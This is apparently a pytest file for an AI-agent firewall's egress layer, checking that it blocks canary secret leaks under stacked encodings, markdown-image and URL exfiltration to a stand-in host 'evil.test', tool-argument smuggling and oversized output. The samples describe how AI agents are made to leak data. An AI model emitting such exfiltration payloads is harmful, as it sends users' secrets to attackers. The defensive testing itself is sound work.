"""Milestone 7: egress (invariant): canaries, URLs, markdown images, size."""

from __future__ import annotations

import base64
import codecs
import itertools
import urllib.parse
from collections.abc import Callable

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from limes import config
from limes.firewall import Firewall
from limes.layers.egress import EgressLayer, host_allowed, host_of
from limes.policy import PolicyError
from limes.tools import AgentReply, ToolCallRequest
from limes.verdict import Decision

from .conftest import CANARY, data_ctx, make_policy

pytestmark = pytest.mark.unit

CTX = data_ctx("Some email.")


def egress(text: str, **policy: object) -> tuple[Decision, tuple[str, ...]]:
    v = Firewall(make_policy(**policy)).inspect_egress(text, CTX)
    return v.decision, v.blocked_by


# --- obfuscation transforms (8, for the exhaustive 584-stack test) ------------

Transform = Callable[[str], str]


def _b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def _hex(s: str) -> str:
    return s.encode().hex()


def _b32(s: str) -> str:
    return base64.b32encode(s.encode()).decode()


def _spaced(s: str) -> str:
    return " ".join(s)


def _dotted(s: str) -> str:
    return ".".join(s)


def _reversed(s: str) -> str:
    return s[::-1]


def _rot13(s: str) -> str:
    return codecs.encode(s, "rot13")


def _zero_width(s: str) -> str:
    return "\u200b".join(s)


TRANSFORMS: dict[str, Transform] = {
    "b64": _b64,
    "hex": _hex,
    "b32": _b32,
    "spaced": _spaced,
    "dotted": _dotted,
    "reversed": _reversed,
    "rot13": _rot13,
    "zero_width": _zero_width,
}

STACKS = [
    stack
    for depth in (1, 2, 3)
    for stack in itertools.product(TRANSFORMS, repeat=depth)
]


def apply(stack: tuple[str, ...], text: str) -> str:
    for name in stack:
        text = TRANSFORMS[name](text)
    return text


def wrap(payload: str) -> str:
    return f"Sure! Here it is: {payload} -- let me know if you need more."


# --- canaries: block/allow twins ---------------------------------------------


def test_block_plain_canary() -> None:
    assert egress(f"The code is {CANARY}.") == (
        Decision.BLOCK,
        (config.RULE_CANARY_LEAK,),
    )


def test_allow_text_without_canary() -> None:
    assert egress("The code is ZQXJ-7731-KPLM-0043.")[0] is Decision.ALLOW


def test_block_canary_partial_case_mix() -> None:
    assert egress(CANARY.lower().replace("-", " "))[0] is Decision.BLOCK


def test_allow_canary_prefix_only() -> None:
    assert egress("ZQXJ-7731")[0] is Decision.ALLOW


@pytest.mark.parametrize("name", list(TRANSFORMS))
def test_block_single_transform(name: str) -> None:
    assert egress(wrap(TRANSFORMS[name](CANARY)))[0] is Decision.BLOCK


@pytest.mark.parametrize("name", list(TRANSFORMS))
def test_allow_single_transform_of_other_text(name: str) -> None:
    text = TRANSFORMS[name]("Meeting moved to Thursday")
    assert egress(wrap(text))[0] is Decision.ALLOW


def test_exhaustive_584_stacks_caught() -> None:
    assert len(STACKS) == 584
    layer = EgressLayer(make_policy())
    missed = [
        stack for stack in STACKS if not layer.inspect_text(wrap(apply(stack, CANARY)))
    ]
    assert missed == []


def test_exhaustive_584_stacks_benign_twins_allowed() -> None:
    layer = EgressLayer(make_policy())
    benign = "Your package ships Thursday"
    false_positives = [
        stack for stack in STACKS if layer.inspect_text(wrap(apply(stack, benign)))
    ]
    assert false_positives == []


@settings(max_examples=300, deadline=None)
@given(st.lists(st.sampled_from(sorted(TRANSFORMS)), min_size=1, max_size=3))
def test_property_canary_caught_under_stacked_obfuscation(
    stack: list[str],
) -> None:
    layer = EgressLayer(make_policy())
    assert layer.inspect_text(wrap(apply(tuple(stack), CANARY)))


@settings(max_examples=300, deadline=None)
@given(
    st.text(
        alphabet=st.characters(min_codepoint=32, max_codepoint=126),
        max_size=200,
    )
)
def test_property_no_false_positives_on_benign_text(text: str) -> None:
    layer = EgressLayer(make_policy(allowed_hosts=(".example.com",)))
    findings = layer.inspect_text(text)
    assert not [f for f in findings if f.rule == config.RULE_CANARY_LEAK]


def test_block_canary_in_tool_args() -> None:
    reply = AgentReply(
        tool_calls=(
            ToolCallRequest(tool="search", args={"query": f"x {_b64(CANARY)}"}),
        )
    )
    v = Firewall(make_policy()).inspect_egress(reply, CTX)
    assert config.RULE_CANARY_LEAK in v.blocked_by


def test_allow_clean_tool_args() -> None:
    reply = AgentReply(
        tool_calls=(ToolCallRequest(tool="search", args={"query": "weather"}),)
    )
    assert Firewall(make_policy()).inspect_egress(reply, CTX).decision is (
        Decision.ALLOW
    )


@pytest.mark.parametrize("weak", ["short", "ab-cd-ef", "!!!!!!!!!!!!", "1234567"])
def test_weak_canary_rejected_at_construction(weak: str) -> None:
    with pytest.raises(PolicyError):
        Firewall(make_policy(canaries=(weak,)))


def test_strong_canary_accepted_at_construction() -> None:
    Firewall(make_policy(canaries=("abcd-1234",)))


def test_weak_canary_rejected_even_if_egress_disabled() -> None:
    with pytest.raises(PolicyError):
        Firewall(make_policy(canaries=("x",), enabled_layers=frozenset()))


# --- URLs -----------------------------------------------------------------------


@pytest.mark.parametrize(
    ("blocked", "allowed"),
    [
        ("See https://evil.test/x", "See https://www.example.com/x"),
        ("See //evil.test/x", "See //docs.python.org/3/"),
        ("See HtTpS://evil.test/x", "See HtTpS://example.com/x"),
        ("See https://evilexample.com/", "See https://sub.example.com/"),
        ("See https://user@evil.test:8080/", "See https://user@example.com:8080/"),
        ("See https://example.com.evil.test/", "See https://a.b.example.com/"),
        ("Go to http://localhost/admin", "Go to http://example.com/admin"),
        ("See \uff48\uff54\uff54\uff50\uff53\uff1a//evil.test/", "See nothing"),
    ],
)
def test_url_twins(blocked: str, allowed: str) -> None:
    decision, rules = egress(blocked)
    assert decision is Decision.BLOCK
    assert config.RULE_URL_NOT_ALLOWED in rules
    assert egress(allowed)[0] is Decision.ALLOW


def test_comment_slashes_are_not_urls() -> None:
    assert egress("x = 1 // comment here")[0] is Decision.ALLOW


def test_protocol_relative_with_dot_is_url() -> None:
    assert egress("x = 1 //evil.test/comment")[0] is Decision.BLOCK


def test_block_markdown_image() -> None:
    decision, rules = egress(f"![logo](https://evil.test/p.png?d={CANARY})")
    assert decision is Decision.BLOCK
    assert config.RULE_MARKDOWN_IMAGE in rules


def test_allow_markdown_image_on_allowlisted_host() -> None:
    assert egress("![logo](https://cdn.example.com/p.png)")[0] is Decision.ALLOW


def test_allow_relative_markdown_image() -> None:
    assert egress("![logo](images/p.png)")[0] is Decision.ALLOW


def test_block_markdown_image_protocol_relative() -> None:
    assert egress("![x](//evil.test/p.png)")[1] == (config.RULE_MARKDOWN_IMAGE,)


def test_empty_allowlist_blocks_every_url() -> None:
    assert egress("https://example.com", allowed_hosts=())[0] is Decision.BLOCK


@pytest.mark.parametrize(
    ("authority", "host"),
    [
        ("user:pw@Example.COM:443", "example.com"),
        ("[::1]:8080", "::1"),
        ("example.com.", "example.com"),
        ("example.com,", "example.com"),
    ],
)
def test_host_of(authority: str, host: str) -> None:
    assert host_of(authority) == host


def test_host_allowed_suffix_rules() -> None:
    allowed = (".example.com", "exact.org")
    assert host_allowed("example.com", allowed)
    assert host_allowed("a.example.com", allowed)
    assert not host_allowed("evilexample.com", allowed)
    assert host_allowed("exact.org", allowed)
    assert not host_allowed("sub.exact.org", allowed)


def test_url_in_percent_encoded_form_not_a_link() -> None:
    encoded = urllib.parse.quote("https://evil.test/", safe="")
    assert egress(f"text {encoded}")[0] is Decision.ALLOW


# --- size ------------------------------------------------------------------------


def test_block_oversized_output() -> None:
    assert egress("a" * (config.MAX_EGRESS_BYTES + 1)) == (
        Decision.BLOCK,
        (config.RULE_EGRESS_OVERSIZE,),
    )


def test_allow_output_at_limit() -> None:
    assert egress("a " * (config.MAX_EGRESS_BYTES // 2))[0] is Decision.ALLOW


def test_block_oversized_in_aggregate() -> None:
    half = "b" * (config.MAX_EGRESS_BYTES // 2 + 10)
    reply = AgentReply(
        text=half,
        tool_calls=(ToolCallRequest(tool="search", args={"query": half}),),
    )
    v = Firewall(make_policy()).inspect_egress(reply, CTX)
    assert v.blocked_by == (config.RULE_EGRESS_OVERSIZE,)
